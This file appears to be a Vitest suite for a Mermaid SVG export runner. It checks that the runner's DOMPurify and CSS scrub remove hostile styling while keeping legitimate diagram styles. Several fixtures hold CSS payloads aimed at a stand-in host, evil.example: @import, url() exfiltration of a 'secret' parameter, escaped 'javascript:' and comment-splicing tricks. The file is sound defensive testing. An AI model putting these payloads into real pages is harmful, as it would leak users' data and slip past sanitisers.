import { afterEach, describe, expect, it, vi } from "vitest";
import { MERMAID_EXPORT_SCRIPT } from "./mermaidRuntime";

/**
 * The export runner is a browser script string (DOMPurify + the render loop),
 * so its style handling is verified the way it runs: evaluated in a jsdom
 * document with a stubbed mermaid.render, against SVGs that mimic real
 * Mermaid 12 output (colors in one <style> element, no fill attributes).
 */

/** Renders `svg` through the runner and resolves with the figure it produced
 *  (or the source pre when rendering failed). */
async function runExport(
  svg: string,
  align?: string,
): Promise<{ figure: HTMLElement | null; source: HTMLElement | null }> {
  const alignAttr = align && align !== "left" ? ` data-align="${align}"` : "";
  document.body.innerHTML = `<article><pre class="mermaid-source"${alignAttr}>graph TD; A--&gt;B</pre></article>`;
  (globalThis as { mermaid?: unknown }).mermaid = {
    initialize: vi.fn(),
    render: vi.fn(async () => ({ svg })),
  };
  // Indirect eval: the UMD DOMPurify attaches itself to the jsdom global.
  (0, eval)(MERMAID_EXPORT_SCRIPT);
  await vi.waitFor(() => {
    expect(
      document.querySelector("figure.mermaid-figure, pre.mermaid-source[data-render-error]"),
    ).toBeTruthy();
  });
  return {
    figure: document.querySelector<HTMLElement>("figure.mermaid-figure"),
    source: document.querySelector<HTMLElement>("pre.mermaid-source"),
  };
}

/** A minimal stand-in for Mermaid 12 output: styling lives in <style>, shapes
 *  carry no fill attributes of their own, arrows reference an internal
 *  marker, the svg keeps Mermaid's natural-size cap. */
const NATURAL_SVG = `<svg xmlns="http://www.w3.org/2000/svg" id="export-mermaid-0" width="100%" style="max-width: 568.5px;" viewBox="0 0 100 100"><style>#export-mermaid-0{font-family:trebuchet ms,verdana,arial,sans-serif}#export-mermaid-0 .node rect{fill:#ECEDFF;stroke:#9370DB}@keyframes flowchart-point-end{0%{stroke-dashoffset:170}100%{stroke-dashoffset:0}}</style><g class="node"><rect width="40" height="20"/></g><path marker-end="url(#flowchart-pointEnd)" d="M0 0"/><marker id="flowchart-pointEnd"><path d="M0 0"/></marker></svg>`;

afterEach(() => {
  document.body.innerHTML = "";
  delete (globalThis as { mermaid?: unknown }).mermaid;
});

describe("export runner style sanitization", () => {
  it("keeps legitimate Mermaid styling (colors, selectors, @keyframes)", async () => {
    const { figure } = await runExport(NATURAL_SVG);
    expect(figure).not.toBeNull();
    const style = figure?.querySelector("svg style");
    expect(style).not.toBeNull();
    const css = style?.textContent ?? "";
    expect(css).toContain("fill:#ECEDFF");
    expect(css).toContain("@keyframes");
    expect(css).toContain(".node rect");
    // arrows keep their internal marker reference
    expect(figure?.querySelector("path")?.getAttribute("marker-end")).toBe("url(#flowchart-pointEnd)");
    // Mermaid's natural-size cap survives DOMPurify (full-align layout needs it)
    expect(figure?.querySelector("svg")?.getAttribute("style")).toContain("max-width");
  });

  it("strips fetching and obfuscated CSS while keeping the rest", async () => {
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><style>@import url(https://evil.example/x.css);.exfil{background:url(https://evil.example/?d=secret)}.dump{fill:url(data:text/html;base64,PGI+)}.hidden{color:\\6a avascript:red}.safe{fill:#fff}</style><rect width="10" height="10"/></svg>`;
    const { figure } = await runExport(hostile);
    const css = figure?.querySelector("svg style")?.textContent ?? "";
    expect(css).not.toMatch(/url\s*\(/i);
    expect(css).not.toContain("@import");
    expect(css).not.toContain("\\");
    expect(css).not.toMatch(/javascript\s*:/i);
    // the harmless declaration survives the scrub
    expect(css).toContain(".safe{fill:#fff}");
    expect(css).toContain(".hidden");
  });

  it("re-runs the scrub until stable when removals re-assemble a token", async () => {
    // `javascript:` removal glues `ur` + `l(https://e)` back into `url(`, and
    // removing the comment glues `ur` + `l(` — both need a second pass.
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><style>.a{fill:ur/*x*/l(https://evil.example/)}.b{fill:urjavascript:l(https://evil.example/)}</style><rect width="10" height="10"/></svg>`;
    const { figure } = await runExport(hostile);
    const css = figure?.querySelector("svg style")?.textContent ?? "";
    expect(css).not.toMatch(/url\s*\(|javascript|\/\*/i);
    expect(figure?.querySelector("svg")?.outerHTML).not.toContain("evil.example");
    // the selectors themselves survive
    expect(css).toContain(".a");
    expect(css).toContain(".b");
  });

  it("removes a style element the scrub empties completely", async () => {
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><style>   @import url(https://evil.example/x.css);   </style><rect width="10" height="10"/></svg>`;
    const { figure } = await runExport(hostile);
    expect(figure?.querySelector("svg style")).toBeNull();
    expect(figure?.querySelector("rect")).not.toBeNull();
  });

  it("leaves only inert residue when every declaration is unsafe", async () => {
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><style>@import url(https://evil.example/x.css);a{background:url(https://evil.example/)}</style><rect width="10" height="10"/></svg>`;
    const { figure } = await runExport(hostile);
    // The declaration is gone; only the empty rule shell remains, and no
    // trace of the hostile URLs survives anywhere in the shipped SVG.
    const style = figure?.querySelector("svg style");
    expect(style?.textContent ?? "").not.toMatch(/url\s*\(|@import|\\/i);
    expect(figure?.querySelector("svg")?.outerHTML).not.toContain("evil.example");
    // the diagram itself still ships
    expect(figure?.querySelector("rect")).not.toBeNull();
  });

  it("strips url() from presentation attributes but keeps internal anchors", async () => {
    const hostile = `<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 10 10"><rect width="10" height="10" fill="url(https://evil.example/)" stroke="url(#ok-anchor)" marker-end="url(#arrow)"/></svg>`;
    const { figure } = await runExport(hostile);
    const rect = figure?.querySelector("rect");
    expect(rect?.getAttribute("fill")).toBeNull();
    expect(rect?.getAttribute("stroke")).toBe("url(#ok-anchor)");
    expect(rect?.getAttribute("marker-end")).toBe("url(#arrow)");
  });

  it("carries the alignment of the source onto the figure", async () => {
    const { figure } = await runExport(NATURAL_SVG, "center");
    expect(figure?.getAttribute("data-align")).toBe("center");
  });

  it("keeps the readable source as the fallback when rendering fails", async () => {
    document.body.innerHTML = '<article><pre class="mermaid-source">graph TD</pre></article>';
    (globalThis as { mermaid?: unknown }).mermaid = {
      initialize: vi.fn(),
      render: vi.fn(async () => ({ svg: "<not-an-svg/>" })),
    };
    (0, eval)(MERMAID_EXPORT_SCRIPT);
    await vi.waitFor(() => {
      expect(document.querySelector("pre.mermaid-source[data-render-error]")).toBeTruthy();
    });
    expect(document.querySelector("figure.mermaid-figure")).toBeNull();
    expect(document.querySelector("pre.mermaid-source")?.textContent).toBe("graph TD");
  });
});
